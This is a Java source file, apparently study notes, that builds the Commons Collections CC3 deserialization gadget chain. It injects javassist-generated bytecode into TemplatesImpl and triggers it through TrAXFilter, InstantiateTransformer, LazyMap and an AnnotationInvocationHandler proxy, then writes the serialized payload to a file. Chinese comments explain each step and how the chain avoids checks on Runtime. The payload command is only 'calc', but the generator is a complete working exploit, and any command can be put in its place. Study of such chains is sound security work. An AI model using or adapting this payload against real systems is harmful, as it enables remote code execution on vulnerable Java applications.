package org.example;

import com.sun.org.apache.xalan.internal.xsltc.trax.TemplatesImpl;
import com.sun.org.apache.xalan.internal.xsltc.trax.TrAXFilter;
import com.sun.org.apache.xalan.internal.xsltc.trax.TransformerFactoryImpl;
import javassist.CannotCompileException;
import javassist.ClassPool;
import javassist.CtClass;
import javassist.CtConstructor;
import org.apache.commons.collections.functors.ChainedTransformer;
import org.apache.commons.collections.functors.ConstantTransformer;
import org.apache.commons.collections.functors.InstantiateTransformer;
import org.apache.commons.collections.map.LazyMap;

import javax.xml.transform.Templates;
import org.apache.commons.collections.Transformer;
import org.junit.Test;
import java.io.*;
import java.lang.reflect.Constructor;
import java.lang.reflect.Field;
import java.lang.reflect.InvocationHandler;
import java.lang.reflect.Proxy;
import java.util.HashMap;
import java.util.Map;

/*
TemplatesImpl JDK中自带类，动态加载字节码
TrAXFilter 转换器，接收Templates对象并创建TransformerHandler，这里利用其构造函数
javassist 字节码操作库，在内存中动态生成Java类
*/

public class CC3 {
    public static void main(String[] args) throws Exception {
        ClassPool pool = ClassPool.getDefault();
        CtClass superclass = pool.get("com.sun.org.apache.xalan.internal.xsltc.runtime.AbstractTranslet");
        CtClass ctClass = pool.makeClass("Test");
        ctClass.setSuperclass(superclass);
        CtConstructor ctConstructor = ctClass.makeClassInitializer();
        ctConstructor.setBody("Runtime.getRuntime().exec(\"calc\");");
        byte[] bytecode = ctClass.toBytecode();
/*
生成能弹出计算器的类的二进制数据：
ClassPool：javassist的类池，用来管理类定义；
AbstractTranslet：是所有TemplatesImpl动态加载的类必须继承的父类；
创建一个名为Test的类，让它继承AbstractTranslet；
添加一个静态构造器（makeClassInitializer），里面的代码会在类加载时执行：Runtime.getRuntime().exec("calc");
最后生成该类的字节码bytecode
*/
        TemplatesImpl templates = new TemplatesImpl();
        Class<? extends TemplatesImpl> templatesClass = templates.getClass();
        Field name = templatesClass.getDeclaredField("_name");
        name.setAccessible(true);
        name.set(templates,"abc");
        Field bytecodes = templatesClass.getDeclaredField("_bytecodes");
        bytecodes.setAccessible(true);
        bytecodes.set(templates,new byte[][]{bytecode});
        Field tfactory = templatesClass.getDeclaredField("_tfactory");
        tfactory.setAccessible(true);
        tfactory.set(templates,new TransformerFactoryImpl());
/*
TemplatesImpl内部三个重要的私有成员变量：
_name 模板名称，不能为null
_bytecodes 存储字节码的二维数组，用来实际加载字节码
_tfactory 转换器工厂，实际加载字节码

通过反射修改私有字段，把我们构造的恶意字节码放进去
设置_tfactory为一个真正的TransformerFactoryImpl实例，否则某些JDK版本可能无法触发
到目前为止，templates对象已经是一个装载了恶意类的模板，一点调用它的newTransformer()方法，就会加载并执行静态构造器中的命令；
*/


//        templates.newTransformer();

//        TrAXFilter trAXFilter = new TrAXFilter(templates);
        InstantiateTransformer instantiateTransformer = new InstantiateTransformer(new Class[]{Templates.class},new Object[]{templates});
//        instantiateTransformer.transform(TrAXFilter.class);

        Transformer[] transformers = new Transformer[]{
                new ConstantTransformer(TrAXFilter.class),
                new InstantiateTransformer(new Class[]{Templates.class},new Object[]{templates})
        };
        ChainedTransformer chainedTransformer = new ChainedTransformer(transformers);

        /*
        InstantiateTransformer是CommonsCollections中的一个Transformer；当调用它的transformer(Class clazz)时，会调用clazz的某个构造方法，参数为指定的Class[]和Object[]；就是说，将来如果一个类（TrAXFilter）作为参数传给instantiateTransformer.transform()，就会调用TrAXFilter的构造函数，且参数类型是Templates，实际参数是我们的templates对象

        ConstantTransformer 不管输入什么，transform始终返回一个固定的对象，这里是TrAXFilter.class
        ChainedTransformer 把多个Transformer连起来，上一个的输出做为下一个的输入；
        整个链的效果就是：
        输入任意对象，ConstantTransformer输出TrAXFilter.class
        InstantiateTransformer接收TrAXFilter.class，调用其构造函数new TrAXFilter(templates)
        到这里，关键的地方就在于TrAXFilter的构造函数的内部会调用templates.newTransformer()，从而触发恶意类加载和命令执行；
        */

        HashMap map = new HashMap();
        Map lazyMap = LazyMap.decorate(map,chainedTransformer);
//        lazyMap.get("abc");

        /*
        LazyMap是CommonsCollections中的装饰器，当调用get(key)且key不存在时，会调用传入的transformer去生成对应的value；
        这里就是把chainedTransformer传进去；如果lazyMap.get("abc");就会手动触发链，但是咱为了反序列化触发，还需要找一个抓手；
        */

        Class<?> aClass = Class.forName("sun.reflect.annotation.AnnotationInvocationHandler");
        Constructor<?> constructor = aClass.getDeclaredConstructor(Class.class, Map.class);
        constructor.setAccessible(true);

        InvocationHandler invocationHandler = (InvocationHandler) constructor.newInstance(Override.class,lazyMap);

        Map proxyMap = (Map) Proxy.newProxyInstance(ClassLoader.getSystemClassLoader(),new Class[]{Map.class},invocationHandler);
        Object o = constructor.newInstance(Override.class,proxyMap);

        serialization(o);
    }
    /*
    AnnotationInvocationHandler是JDK内部处理注解的类，实现了InvocationHandler接口，在反序列化时会自动调用某些方法
    先创建一个AnnotationInvocationHandler实例，传入Override.class和lazyMap
    然后用这个handler生成一个动态代理对象proxyMap，代理Map接口。任何对proxyMap的方法调用都会转发给AnnotationInvocationHandler
    最后再次创建一个新的AnnotationInvocationHandler对象，参数是Override.class和proxyMap，最外层的这个handler才是真正要序列化的对象；

    为什么这么麻烦？
    因为当反序列化AnnotationInvocationHandler时，它的readObject方法里会调用this.memberValues.entrySet()，而memberValues就是我们传入的proxyMap。调用entrySet()时会触发代理的invoke，最终调用到LazyMap.get的某个方法（比如entrySet内部会调用get来获取注解值），从而触发整个Transformer链；

    为什么需要两层包装？
    只有一个AnnotationInvocationHandler时，反序列化会调用它的readObject→遍历memberValues的entrySet()；
    如果memberValues直接是LazyMap，那么entrySet()不会触发LazyMap.get（entrySet只是返回Set，内部不会自动调用get）。因此，只包一层无法触发漏洞；
    解决方案：让memberValues变成一个动态代理对象。当readObject遍历memberValues.entrySet() 时，这个调用会被代理的invoke方法拦截，然后我们可以在invoke方法里额外调用一次LazyMap.get，从而触发Transformer链；

    如果memberValues是一个动态代理对象，调用memberValues.entrySet()会触发代理的invoke方法；
    而在AnnotationInvocationHandler的invoke方法中，有一个分支会调用memberValues.get()；
    正是这个get触发了LazyMap的缺省值生成机制，进而执行ChainedTransformer

    第一层：创建代理对象proxyMap，它作为第二层AnnotationInvocationHandler的memberValues。当外层的readObject调用memberValues.entrySet() 时，会触发代理的 invoke→调用LazyMap.get→执行恶意Transformer链；
    */

    public static void serialization(Object obj) throws Exception{
        ObjectOutputStream oos = new ObjectOutputStream(new FileOutputStream("ser.txt"));
        oos.writeObject(obj);
        oos.close();
    }

    @Test
    public void deserialization() throws Exception{
        ObjectInputStream ois = new ObjectInputStream(new FileInputStream("ser.txt"));
        ois.readObject();
    }
}
/*
于CC不同的是，改用TemplatesImpl加载字节码，绕过了一些对Runtime的检测，因为某些环境下Runtime类会被禁止，最后依赖TrAXFilter这个类的构造函数来触发newTransformer
*/
